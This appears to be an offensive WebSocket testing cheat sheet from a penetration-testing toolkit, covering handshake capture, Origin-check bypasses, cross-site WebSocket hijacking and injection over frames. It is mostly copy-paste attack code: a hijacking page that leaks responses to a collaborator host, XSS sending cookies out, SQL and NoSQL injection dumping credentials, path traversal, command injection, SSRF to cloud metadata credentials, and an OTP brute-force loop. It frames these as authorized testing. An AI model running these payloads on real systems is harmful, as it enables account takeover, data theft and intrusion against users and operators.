# WebSocket Arsenal — `godmode-websocket-security`

Exhaustive, copy-paste WebSocket testing set. Authorized testing only: planted victim accounts, canary data, privately-hosted PoC pages, a second test client you control — never live users. `SKILL.md` carries the methodology and curated picks; this file is the long tail.

Legend: `$SESS`/`$TOKEN` = victim credential captured for a planted account; `<id>.oast.site` = your collaborator.

---

## 1. Find & capture the handshake

```javascript
// In client JS, look for:
new WebSocket("wss://api.target.tld/ws?token=eyJ...")   // token-in-URL (leak-prone)
new WebSocket("wss://chat.target.tld/socket")           // cookie-auth (CSWSH candidate)
// wrappers:
//   socket.io   -> /socket.io/?EIO=4&transport=websocket   (then 40/42[...] framing)
//   SockJS      -> /sockjs/<server>/<session>/websocket
//   STOMP       -> CONNECT / SEND / SUBSCRIBE text frames over WS
//   GraphQL-WS  -> subprotocol graphql-transport-ws: {"type":"connection_init"} then subscribe
```

The upgrade is an ordinary HTTP request — capture it in Burp (WebSockets history). Note exactly how the connection is authorized: **cookie only** (CSWSH candidate), **token in query** (leak/reuse), or **first-message auth** (test pre-auth message acceptance).

---

## 2. Origin-validation bypass matrix

Replay the handshake with each `Origin` and watch for `101 Switching Protocols`. A check using `startsWith`/`contains`/unanchored regex is bypassable.

```text
Origin: https://evil.attacker.tld             # no check at all → CSWSH
Origin: null                                  # sandboxed iframe / data: / redirect chain
                                              #   (CVE-2026-27977 Next.js: null was an allowlist hole)
(Origin header omitted)                       # non-browser default-allow
Origin: https://app.target.tld.evil.tld       # suffix not anchored
Origin: https://evil-app.target.tld           # substring / contains match
Origin: https://apptarget.tld                 # missing dot / loose regex
Origin: https://app.target.tld.evil.tld:443   # port confusion
Origin: http://app.target.tld                 # scheme downgrade accepted?
Origin: https://127.0.0.1  / https://1.2.3.4  # IP-literal allowed? (CVE-2025-30360 webpack-dev-server < 5.2.1)
Origin: https://app.target.tld%60.evil.tld    # parser-differential (backtick/encoded)
```

Server-code tells (grep the repo when source is available):

```go
Upgrader{CheckOrigin: func(r *http.Request) bool { return true }}   // gorilla/websocket — any origin
```

```javascript
if (origin.includes("target.tld")) allow()      // substring — bypass with evil-target.tld.me
if (origin.startsWith("https://app.target"))     // prefix — bypass with https://app.target.evil.tld
```

---

## 3. Enumerate message types

```bash
# websocat — raw interactive client
websocat "wss://api.target.tld/ws" -H "Cookie: session=$SESS"
echo '{"type":"ping"}' | websocat -n1 "wss://api.target.tld/ws" -H "Cookie: session=$SESS"
# wsrepl (Doyensec) — interactive REPL, bootstrap from a Burp upgrade request, scriptable
wsrepl -u "wss://api.target.tld/ws" -t "$TOKEN"
# socket.io client probe
websocat "wss://api.target.tld/socket.io/?EIO=4&transport=websocket"
```

Catalog each message `type`/schema and its server-side effect (DB write, broadcast, command, render, fetch).

---

## 4. CSWSH PoC page (serve privately, planted victim only)

```html
<!-- Victim (your planted test account) visits while logged into target in the same browser -->
<script>
  var ws = new WebSocket("wss://api.target.tld/ws");    // cookies auto-attached
  ws.onopen = function () {
    ws.send(JSON.stringify({ type: "getMessages" }));   // read sensitive data
    ws.send(JSON.stringify({ type: "getProfile" }));
    // state-changing variant:
    // ws.send(JSON.stringify({ type: "updateEmail", email: "attacker@evil.tld" }));
  };
  ws.onmessage = function (e) {
    fetch("https://<id>.oast.site/leak?d=" + encodeURIComponent(e.data), { mode: "no-cors" });
  };
</script>
```

Impact ladder: read-only replies → info disclosure; action messages succeed → state-changing CSWSH (often ATO-adjacent). Enumerate the full message set before scoring severity. Exfiltrate only a **canary** you planted.

---

## 5. Per-field message injection

Treat every frame field as untrusted input into whatever sink the server routes it to. WAFs inspect HTTP bodies, not frames — retry any REST-blocked payload here.

```json
// Stored/reflected XSS broadcast to other clients (fires in a SECOND test client you control)
{"type":"chat","room":"lobby","text":"<img src=x onerror=alert(document.domain)>"}
{"type":"chat","text":"<svg/onload=fetch('https://<id>.oast.site/'+document.cookie)>"}
// SQLi over WS (errors often swallowed → use boolean/timing; confirm with godmode-sqli)
{"type":"search","q":"test' AND SLEEP(5)-- -"}
{"type":"search","q":"test' UNION SELECT username,password FROM users-- -"}
// NoSQL operator injection
{"type":"login","user":"admin","pass":{"$ne":null}}
{"type":"filter","where":{"$where":"sleep(5000)"}}
// command / path traversal / SSRF sinks
{"type":"export","path":"../../../../etc/passwd"}
{"type":"convert","cmd":"file.png; id"}
{"type":"fetch","url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
{"type":"fetch","url":"https://<id>.oast.site/"}       // blind confirm
```

---

## 6. Auth & per-message authorization (BOLA/BFLA over WS)

Many apps authorize only at connect, then trust every frame.

```json
// pre-auth: issue data/action messages BEFORE the auth message
{"type":"getMessages"}                                  // sent before {"type":"auth",...}
// BOLA over WS: another user's object id
{"type":"getMessages","userId":"<other user id>"}       {"type":"getOrder","id":<A_id>}
// BFLA over WS: admin/privileged message types from a low-priv socket
{"type":"admin:broadcast","text":"x"}   {"type":"admin:deleteUser","id":<id>}
// token-in-URL reuse: the wss URL token is logged/shareable — replay it from a new context
```

---

## 7. Rate / flooding (cap volume — OPSEC)

```bash
# no per-message rate limit → brute OTP/login over frames (bypasses HTTP limiters). Short burst only.
for i in $(seq 0 50); do printf '{"type":"verify","code":"%06d"}\n' "$i"; done \
  | websocat "wss://api.target.tld/ws" -H "Cookie: session=$SESS"
```

---

## 8. socket.io / STOMP / GraphQL-over-WS framing cheats

```text
socket.io event:   42["eventName",{"arg":"value"}]        # 4=message,2=event; inject into arg
socket.io ack:     42<id>["event",{...}]
STOMP:             SEND\ndestination:/queue/x\n\n<body>\x00    # inject into destination/body
GraphQL-WS:        {"id":"1","type":"subscribe","payload":{"query":"subscription{...}"}}
```

---

## 9. Safe-PoC checklist

- CSWSH: private PoC page, planted victim account, exfil a planted **canary** to your OAST. Screenshot the forged-Origin `101`, the attacker page, the leaked canary.
- Injection: `alert(document.domain)`/DOM marker delivered to a **second test client**; SQLi via a safe read (`version()`); SSRF via OAST/non-sensitive internal read. No destructive writes.
- Authz: two planted accounts + canary object; show the low-priv/other-user socket reaching it.
- Flooding: short burst only; never degrade the channel for real users.
